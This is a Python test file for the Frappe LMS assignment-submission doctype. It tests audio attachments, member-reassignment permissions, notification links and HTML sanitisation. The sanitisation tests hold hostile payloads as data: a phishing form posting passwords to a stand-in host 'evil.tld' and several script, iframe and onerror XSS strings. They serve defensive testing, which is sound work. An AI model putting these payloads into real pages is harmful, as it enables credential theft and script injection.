# Copyright (c) 2021, Frappe and Contributors
# See license.txt

import frappe

from lms.lms.doctype.lms_assignment_submission.lms_assignment_submission import save_own_submission
from lms.lms.test_helpers import (
	BaseTestUtils,
	MemberOwnershipTestMixin,
	released_frappe_sanitizer,
	released_sanitize_html,
)


class TestLMSAssignmentSubmission(MemberOwnershipTestMixin, BaseTestUtils):
	@classmethod
	def setUpClass(cls):
		super().setUpClass()
		cls.student_a = cls._create_user("rtv.student.a@example.com", "Student", "Alpha", ["LMS Student"])
		cls.student_b = cls._create_user("rtv.student.b@example.com", "Student", "Bravo", ["LMS Student"])
		cls.moderator = cls._create_user("rtv.moderator@example.com", "Mod", "Erator", ["Moderator"])
		cls.assignment = cls._create_assignment()
		# A learner answers only an assignment a course of theirs places.
		instructor = cls._create_user("rtv.instructor@example.com", "In", "Structor", ["Course Creator"])
		course = cls._create_course(title="Assignment Submission Course", instructor=instructor.name)
		cls._place_in_lesson(course.name, "LMS Assignment", cls.assignment.name)
		cls._create_enrollment(cls.student_a.name, course.name)
		cls._create_enrollment(cls.student_b.name, course.name)
		existing = frappe.db.exists("LMS Assignment", {"title": "Audio Submission Assignment"})
		cls.audio_assignment = (
			frappe.get_doc("LMS Assignment", existing)
			if existing
			else frappe.get_doc(
				{
					"doctype": "LMS Assignment",
					"title": "Audio Submission Assignment",
					"question": "Record your answer.",
					"type": "Audio",
					"grade_assignment": 1,
				}
			).insert()
		)
		cls._place_in_lesson(course.name, "LMS Assignment", cls.audio_assignment.name)

	def tearDown(self):
		frappe.set_user("Administrator")
		super().tearDown()

	def _new_submission(self, member=None, answer="submission answer"):
		doc = frappe.new_doc("LMS Assignment Submission")
		doc.assignment = self.assignment.name
		if member is not None:
			doc.member = member
		doc.answer = answer
		return doc

	def _new_doc(self, member=None, variant=0):
		return self._new_submission(member=member)

	def _audio_submission(self, attachment):
		name = save_own_submission(self.audio_assignment.name, assignment_attachment=attachment)
		return frappe.get_doc("LMS Assignment Submission", name)

	def test_an_audio_assignment_takes_an_m4a_recording(self):
		frappe.set_user(self.student_a.name)
		self.assertEqual(self._audio_submission("/files/pitch.m4a").type, "Audio")

	def test_an_audio_assignment_refuses_a_file_that_is_not_audio(self):
		frappe.set_user(self.student_a.name)
		with self.assertRaises(frappe.ValidationError):
			self._audio_submission("/files/notes.pdf")

	def test_student_cannot_reassign_member_on_update(self):
		frappe.set_user(self.student_a.name)
		doc = frappe.get_doc("LMS Assignment Submission", save_own_submission(self.assignment.name, "Mine"))
		doc.member = self.student_b.name
		with self.assertRaises(frappe.PermissionError):
			doc.save()

	def test_nobody_reassigns_member_on_update(self):
		frappe.set_user(self.moderator.name)
		doc = self._new_submission(member=self.student_a.name)
		doc.insert()
		doc.member = self.student_b.name
		with self.assertRaises(frappe.CannotChangeConstantError):
			doc.save()

	# --- Form-control stripping (defence in depth; see lms/lms/html_sanitizer.py) ---
	#
	# Frappe's write-time allowlist keeps form/input/button, so a phishing form used
	# to reach the database intact and every non-SPA consumer -- notably the
	# "instructor left a comment" email, which mails `comments` as email_content --
	# rendered it live.

	PHISHING_FORM = (
		'<form action="https://evil.tld/steal" method="post">'
		'<input name="password" type="password"><button>Login</button></form>'
	)
	RICH_TEXT = (
		"<p><b>bold</b> <i>italic</i></p><ul><li>one</li></ul>"
		'<a href="https://ok">link</a><img src="/files/x.png"><h3>Heading</h3><br>'
	)

	def _graded_submission(self, **fields):
		doc = self._new_submission(member=self.student_a.name)
		doc.update(fields)
		doc.insert()
		return doc

	def _stored(self, doc, fieldname):
		return frappe.db.get_value("LMS Assignment Submission", doc.name, fieldname)

	# Ticket 68647 finding 2: frappe's allowlist keeps form controls, so a phishing
	# form stored intact and only the SPA dropped it -- not the notification email.
	def test_a_phishing_form_in_comments_is_not_stored(self):
		doc = self._graded_submission(comments=self.PHISHING_FORM, status="Pass")
		stored = self._stored(doc, "comments")
		for tag in ("<form", "<input", "<button"):
			self.assertNotIn(tag, stored)
		# The control is gone, the words it wrapped are not.
		self.assertIn("Login", stored)

	def test_a_phishing_form_in_the_answer_is_not_stored(self):
		doc = self._graded_submission(answer=self.PHISHING_FORM)
		stored = self._stored(doc, "answer")
		for tag in ("<form", "<input", "<button"):
			self.assertNotIn(tag, stored)

	def test_every_form_control_tag_is_stripped(self):
		markup = (
			"<fieldset><label>Name</label><textarea>note</textarea>"
			"<select><option>one</option></select></fieldset>"
		)
		doc = self._graded_submission(comments=markup, status="Pass")
		stored = self._stored(doc, "comments")
		for tag in ("<fieldset", "<label", "<textarea", "<select", "<option"):
			self.assertNotIn(tag, stored)
		self.assertIn("Name", stored)
		self.assertIn("note", stored)

	def test_legitimate_rich_text_survives(self):
		doc = self._graded_submission(comments=self.RICH_TEXT, status="Pass")
		stored = self._stored(doc, "comments")
		for markup in (
			"<b>bold</b>",
			"<i>italic</i>",
			"<ul>",
			"<li>one</li>",
			'href="https://ok"',
			'<img src="/files/x.png">',
			"<h3>Heading</h3>",
			"<br>",
		):
			self.assertIn(markup, stored)

	def test_sanitizing_the_same_value_twice_does_not_change_it(self):
		doc = self._graded_submission(comments=self.PHISHING_FORM + self.RICH_TEXT, status="Pass")
		after_first_save = self._stored(doc, "comments")
		doc.reload()
		doc.save()
		self.assertEqual(self._stored(doc, "comments"), after_first_save)

	def test_script_iframe_and_event_handlers_are_still_stripped(self):
		markup = (
			'<script>alert(1)</script><iframe src="https://evil.tld"></iframe><img src=x onerror=alert(1)>'
		)
		doc = self._graded_submission(comments=markup, status="Pass")
		stored = self._stored(doc, "comments")
		for tag in ("<script", "<iframe", "onerror"):
			self.assertNotIn(tag, stored)

	JSON_SHAPED_XSS = '"<img src=x onerror=alert(1)>"'

	def _save_on_released_frappe(self, comments):
		with released_frappe_sanitizer():
			return self._graded_submission(comments=comments, status="Pass")

	def test_json_shaped_comments_are_sanitised_on_released_frappe(self):
		self.assertEqual(released_sanitize_html(self.JSON_SHAPED_XSS), self.JSON_SHAPED_XSS)
		stored = self._stored(self._save_on_released_frappe(self.JSON_SHAPED_XSS), "comments")
		self.assertNotIn("onerror", stored)
		self.assertIn("<img", stored)

	def test_plain_text_comments_are_stored_unchanged(self):
		text = "Tom & Jerry: 5 > 3"
		self.assertEqual(self._stored(self._save_on_released_frappe(text), "comments"), text)

	# Guards the grading notification linking to the SPA's submission route.
	# The link came in #1223; this branch's route moves had to keep it in step.
	# Added on feat/assessment-visual-redesign with the assignment route changes.
	def test_update_notification_links_to_the_submission_page(self):
		frappe.set_user(self.moderator.name)
		submission = self._new_submission(member=self.student_a.name)
		submission.insert()

		submission.comments = "Looks good"
		submission.evaluator = "Administrator"
		submission.trigger_update_notification()

		log_name = frappe.db.get_value(
			"Notification Log",
			{"document_type": submission.doctype, "document_name": submission.name},
			"name",
		)

		link = frappe.db.get_value("Notification Log", log_name, "link")
		self.assertEqual(
			link,
			f"/lms/assignment-submission/{submission.assignment}/{submission.name}",
		)
